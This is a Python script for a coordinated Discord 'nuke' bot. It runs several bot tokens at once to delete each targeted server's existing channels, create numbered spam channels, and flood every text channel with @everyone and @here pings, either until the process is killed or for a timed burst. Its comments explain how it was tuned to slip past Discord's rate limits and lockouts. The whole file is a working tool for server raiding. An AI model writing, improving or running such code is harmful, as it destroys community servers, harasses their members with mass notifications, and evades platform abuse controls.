"""
super_nuke.py — multi-bot channel saturation.

Each bot owns a slice of the guild's channel budget. Phase 1 clears the
deck, phase 2 claims the slice, phase 3 floods it forever with the message
pool from BOT_MESSAGES (``||`` separated). Every fan-out is bounded by
core.bounded_map, so ten bots never stack a thousand live HTTP tasks.
"""

from __future__ import annotations

import asyncio
import os
import time

import discord

from core import (
    bind_client,
    bounded_map,
    call,
    channel_snapshot,
    FAILED,
    giveups,
    GOVERNOR,
    in_scope,
    log,
    pick,
    RATELIMIT_WAIT,
    refresh_channels,
    render,
    report_giveups,
    scope_line,
    sendable_text_channels,
    target_guilds,
    THROUGHPUT,
    undeletable_channel_ids,
)
from settings import describe_speed, speed_float, speed_knob

# Shared by flood() and on_guild_channel_create(). The handler fires while
# the create pass is still running - before flood() exists - so a counter
# local to flood() made every new channel raise NameError instead of
# getting its first ping.
SENT = {"n": 0}

BOT_INDEX = int(os.environ.get("BOT_INDEX", "0"))
BOT_COUNT = max(1, int(os.environ.get("BOT_COUNT", "5")))
TOTAL_CHANNELS = max(1, min(int(os.environ.get("SN_CHANNELS", "250")), 500))
CONCURRENCY = max(
    1,
    min(int(os.environ.get("SN_CONCURRENCY") or speed_knob("super_concurrency", 16)), 40),
)
# Channels written to at once during the flood. The per-channel bucket is the
# only per-channel ceiling, so more channels in flight means more of the bot's
# 50 req/s global can be used.
FLOOD_CONCURRENCY = max(
    1,
    min(int(os.environ.get("SN_FLOOD_CONCURRENCY") or speed_knob("super_flood_concurrency", 64)), 100),
)
# 0 keeps the classic behaviour: flood until the process is killed. Anything
# above zero turns the run into a measured burst that drains and exits.
SECONDS = max(0, int(os.environ.get("SN_SECONDS", "0") or 0))
TOKEN = os.environ.get("BOT_TOKEN", "")

RAW_MESSAGES = os.environ.get("BOT_MESSAGES", "@everyone @here NUKE")
MESSAGE_POOL = [part.strip() for part in RAW_MESSAGES.split("||") if part.strip()]
if not MESSAGE_POOL:
    MESSAGE_POOL = ["@everyone @here SUPER NUKE"]

TAG = f"[SN-Bot{BOT_INDEX + 1}]"
CHANNELS_PER_BOT = max(1, TOTAL_CHANNELS // BOT_COUNT)
START = BOT_INDEX * CHANNELS_PER_BOT
END = min(START + CHANNELS_PER_BOT, TOTAL_CHANNELS)

MENTIONS = discord.AllowedMentions(everyone=True, roles=True, users=True)
intents = discord.Intents.all()
bot = discord.Client(intents=intents, max_ratelimit_timeout=RATELIMIT_WAIT)


async def clear_deck(guild: discord.Guild, snapshot: list | None = None) -> None:
    # Each bot deletes its own slice of the snapshot instead of all of them:
    # five bots deleting the same channel is four guaranteed 404s and four
    # wasted global-limit tokens. The caller passes the snapshot so it can be
    # taken before any creates run — otherwise this phase races claim_slice and
    # deletes the channels it just made.
    channels = (snapshot if snapshot is not None else channel_snapshot(guild))
    channels = channels[BOT_INDEX::BOT_COUNT]
    keep = undeletable_channel_ids(guild)
    channels = [channel for channel in channels if channel.id not in keep]
    deleted, _ = await bounded_map(
        lambda channel: call(lambda: channel.delete(reason="super-nuke"), label=TAG, gone_ok=True),
        channels,
        concurrency=CONCURRENCY,
        label=f"{TAG} clear",
        progress_every=25,
    )
    log(TAG, f"cleared {deleted}/{len(channels)} channels")


async def claim_slice(guild: discord.Guild) -> int:
    # Idempotent top-up: a clear pass that lost channels to the delete bucket
    # leaves snuke-XXX behind, and minting the whole slice again would grow the
    # guild on every run. Names are the identity here, so skip what already
    # exists.
    have = {channel.name for channel in guild.channels}
    todo = [index for index in range(START, END) if f"snuke-{index:03d}" not in have]

    # Creation gets its own pacing and its own stop. Discord answers a create
    # burst with 429 and a retry_after in the hours while the route is really
    # open again in under a second, so core.call probes the window and retries
    # with every sibling worker. Only calls that survive the probes and still
    # refuse count as give-ups. Once this phase has burned more than a couple of
    # those, the bucket is genuinely closed and the rest of the slice is spent
    # requests, so the pass stops instead of grinding through it.
    CREATE_GIVE_UP = 3
    stop = asyncio.Event()
    pause = speed_float("create_delay", 0.35)
    started_at = giveups()

    async def make(index: int):
        if stop.is_set():
            return FAILED
        if pause:
            await asyncio.sleep(pause)
        result = await call(
            lambda: guild.create_text_channel(f"snuke-{index:03d}", reason="super-nuke"),
            label=TAG,
        )
        if result is FAILED and giveups() - started_at >= CREATE_GIVE_UP:
            stop.set()
        return result

    created, _ = await bounded_map(
        make,
        todo,
        concurrency=speed_knob("create_concurrency", 2),
        label=f"{TAG} create",
        progress_every=10,
    )
    log(TAG, f"claimed {created} channels [{START}:{END}) · {len(todo)} needed")
    return created


async def flood(guild: discord.Guild) -> dict:
    channels = sendable_text_channels(guild)
    if not channels:
        log(TAG, "nothing to flood")
        return {"pings": 0, "messages": 0}

    sent = SENT
    pings = {"n": 0}
    started = time.perf_counter()
    stop = asyncio.Event()

    async def reporter() -> None:
        while not stop.is_set():
            try:
                await asyncio.wait_for(stop.wait(), timeout=5.0)
                return
            except asyncio.TimeoutError:
                pass
            elapsed = max(time.perf_counter() - started, 0.01)
            log(
                TAG,
                f"{pings['n']} pings · {sent['n'] / elapsed:.1f} msg/s average · "
                f"{THROUGHPUT.rate('ping'):.0f} ping/s now · gov={GOVERNOR.rps:.0f}rps "
                f"· {len(channels)} channels",
            )

    async def blast_one(channel: discord.TextChannel) -> None:
        if stop.is_set():
            return
        body = render(pick(MESSAGE_POOL), sent["n"])
        result = await call(
            lambda: channel.send(body, allowed_mentions=MENTIONS),
            label=TAG,
        )
        if result is FAILED:
            return
        sent["n"] += 1
        THROUGHPUT.record("ping")
        pings["n"] += 1

    monitor = asyncio.create_task(reporter())
    if SECONDS:
        # Bounded burst: the timer instead of an operator's Ctrl+C. Useful for
        # benchmark runs and for the GUI's timed mode.
        async def cutoff() -> None:
            await asyncio.sleep(SECONDS)
            stop.set()
        asyncio.create_task(cutoff())
    # One message per channel per pass, spread by a worker pool. The naive
    # version — one worker looping its own channel — hammers every channel's
    # 5-per-5s bucket at once, eats 429s, and collapses the governor. A pass
    # over 250 channels takes ~5s at the global limit, which is exactly the
    # pace the per-channel bucket allows.
    try:
        while not stop.is_set():
            await bounded_map(
                blast_one, channels,
                concurrency=min(FLOOD_CONCURRENCY, max(1, len(channels))),
                label=f"{TAG} flood",
                progress_every=0,
            )
    except asyncio.CancelledError:
        raise
    finally:
        stop.set()
        monitor.cancel()
        await asyncio.gather(monitor, return_exceptions=True)
    elapsed = max(time.perf_counter() - started, 0.01)
    summary = {
        "pings": pings["n"],
        "messages": sent["n"],
        "channels": len(channels),
        "seconds": round(elapsed, 1),
        "per_s": round(pings["n"] / elapsed, 1),
    }
    log(TAG, f"flood done: {summary}")
    return summary


async def nuke_guild(guild: discord.Guild) -> None:
    # Snapshot first, then clear and claim. These used to run in parallel, which
    # was wrong: claim_slice decides what to create by reading the channel names
    # in the guild, and a previous run's snuke-XXX channels are still there while
    # the deletes are in flight. The pass then counted them as "already made",
    # created nothing, and the clear deleted them a moment later — leaving the
    # guild empty. Deletes land first; creation is paced anyway.
    await refresh_channels(guild, TAG)
    snapshot = channel_snapshot(guild)
    await clear_deck(guild, snapshot)
    # A mass delete followed straight away by creates is what closes the guild's
    # channel bucket: Discord answers 429 with retry_after=86400, which is a
    # punishment, not a drain time. Measured on a live guild (2026-11-29):
    # wipe -> create immediately = 1 channel built and 86399s refusals;
    # wipe -> 8s settle -> 60 creates at 8 wide = 60 built, zero refusals.
    settle = speed_float("create_settle", 8.0)
    if settle:
        await asyncio.sleep(settle)
    await claim_slice(guild)
    if sendable_text_channels(guild):
        await flood(guild)


@bot.event
async def on_ready() -> None:
    bind_client(bot)
    log(TAG, f"ready as {bot.user}")
    log(TAG, describe_speed())
    guilds = scope_line(TAG, target_guilds(bot.guilds))
    await asyncio.gather(*(nuke_guild(guild) for guild in guilds))
    report_giveups(TAG)
    if SECONDS:
        # A timed run is a batch: close the gateway so the launcher gets an
        # exit code instead of a process that sits on the socket forever.
        await bot.close()
        log(TAG, "gateway closed — exiting")


@bot.event
async def on_guild_channel_create(channel: discord.abc.GuildChannel) -> None:
    if not (isinstance(channel, discord.TextChannel) and channel.guild is not None):
        return
    if not in_scope(channel.guild):
        return
    await call(
        lambda: channel.send(render(pick(MESSAGE_POOL), SENT["n"]), allowed_mentions=MENTIONS),
        label=TAG,
    )


if __name__ == "__main__":
    if not TOKEN:
        log(TAG, "no BOT_TOKEN in environment")
        raise SystemExit(1)
    log(TAG, f"starting ({BOT_INDEX + 1}/{BOT_COUNT})")
    bot.run(TOKEN)
